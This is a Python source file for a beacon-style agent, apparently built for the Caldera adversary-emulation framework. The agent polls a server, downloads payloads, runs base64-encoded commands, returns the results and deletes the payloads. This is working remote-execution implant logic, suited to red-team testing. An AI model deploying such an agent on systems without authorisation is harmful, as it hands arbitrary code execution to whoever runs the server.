from __future__ import annotations

import json
import logging
import time
from pathlib import Path as PathLib
from typing import Any

from volvagia.bootstrap import is_clear_history_bootstrap, skipped_bootstrap_result
from volvagia.executor import default_payload_dir, run_instruction
from volvagia.http_client import BeaconClient
from volvagia.profile import build_profile, trimmed_profile

log = logging.getLogger("volvagia")


def parse_instructions(beacon: dict[str, Any]) -> list[dict[str, Any]]:
    raw = beacon.get("instructions")
    if not raw:
        return []
    if isinstance(raw, str):
        items = json.loads(raw)
    else:
        items = raw
    parsed: list[dict[str, Any]] = []
    for item in items:
        if isinstance(item, str):
            parsed.append(json.loads(item))
        else:
            parsed.append(item)
    return parsed


class VolvagiaAgent:
    def __init__(
        self,
        server: str,
        group: str,
        platform: str,
        executors: list[str],
        paw: str | None,
        user_agent: str,
        verify_tls: bool,
        payload_dir: PathLib | None = None,
        skip_caldera_bootstrap: bool = True,
    ) -> None:
        self.server = server.rstrip("/")
        self.group = group
        self.platform = platform
        self.executors = executors
        self.paw = paw
        self.client = BeaconClient(user_agent=user_agent, verify_tls=verify_tls)
        self.payload_dir = payload_dir or default_payload_dir()
        self.watchdog = 0
        self.sleep_seconds = 60
        self.skip_caldera_bootstrap = skip_caldera_bootstrap

    def run_forever(self) -> None:
        last_success = time.monotonic()
        profile = build_profile(
            server=self.server,
            group=self.group,
            paw=self.paw,
            platform=self.platform,
            executors=self.executors,
        )
        self.paw = profile["paw"]
        log.info("Volvagia agent online paw=%s server=%s", self.paw, self.server)

        while True:
            try:
                beacon = self.client.post_beacon(self.server, profile)
                last_success = time.monotonic()
            except Exception as exc:
                log.warning("Beacon failed: %s", exc)
                if self.watchdog and (time.monotonic() - last_success) >= self.watchdog:
                    log.error("Watchdog expired; exiting")
                    return
                time.sleep(min(self.sleep_seconds, 30))
                continue

            if beacon.get("paw"):
                profile["paw"] = beacon["paw"]
                self.paw = profile["paw"]

            self.sleep_seconds = int(beacon.get("sleep") or self.sleep_seconds)
            self.watchdog = int(beacon.get("watchdog") or 0)

            for instruction in parse_instructions(beacon):
                self._run_one(profile, instruction)

            time.sleep(self.sleep_seconds)

    def _run_one(self, profile: dict, instruction: dict[str, Any]) -> None:
        link_id = instruction["id"]
        executor = instruction.get("executor", "cmd")
        timeout = int(instruction.get("timeout") or 60)
        payloads = instruction.get("payloads") or []
        command_b64 = instruction["command"]

        if self.skip_caldera_bootstrap and is_clear_history_bootstrap(command_b64):
            log.info("Skipping Caldera bootstrap (clear command history) link=%s", link_id)
            result = skipped_bootstrap_result(link_id)
        else:
            for name in payloads:
                self._fetch_payload(profile, name)
            result = run_instruction(
                executor=executor,
                command_b64=command_b64,
                timeout=timeout,
                payload_dir=self.payload_dir,
            )
            result["id"] = link_id

        trimmed = trimmed_profile(profile)
        trimmed["results"] = [result]
        try:
            self.client.post_beacon(self.server, trimmed)
            log.info("Submitted result for link %s", link_id)
        except Exception as exc:
            log.warning("Failed to submit result for %s: %s", link_id, exc)

        pause = int(instruction.get("sleep") or 0)
        if pause:
            time.sleep(pause)

        if instruction.get("delete_payload", True):
            for name in payloads:
                path = self.payload_dir / PathLib(name).name
                if path.exists():
                    path.unlink(missing_ok=True)

    def _fetch_payload(self, profile: dict, filename: str) -> None:
        dest = self.payload_dir / PathLib(filename).name
        if dest.exists():
            return
        log.info("Downloading payload %s", filename)
        data = self.client.download_payload(
            self.server,
            profile["paw"],
            profile["platform"],
            filename,
        )
        dest.write_bytes(data)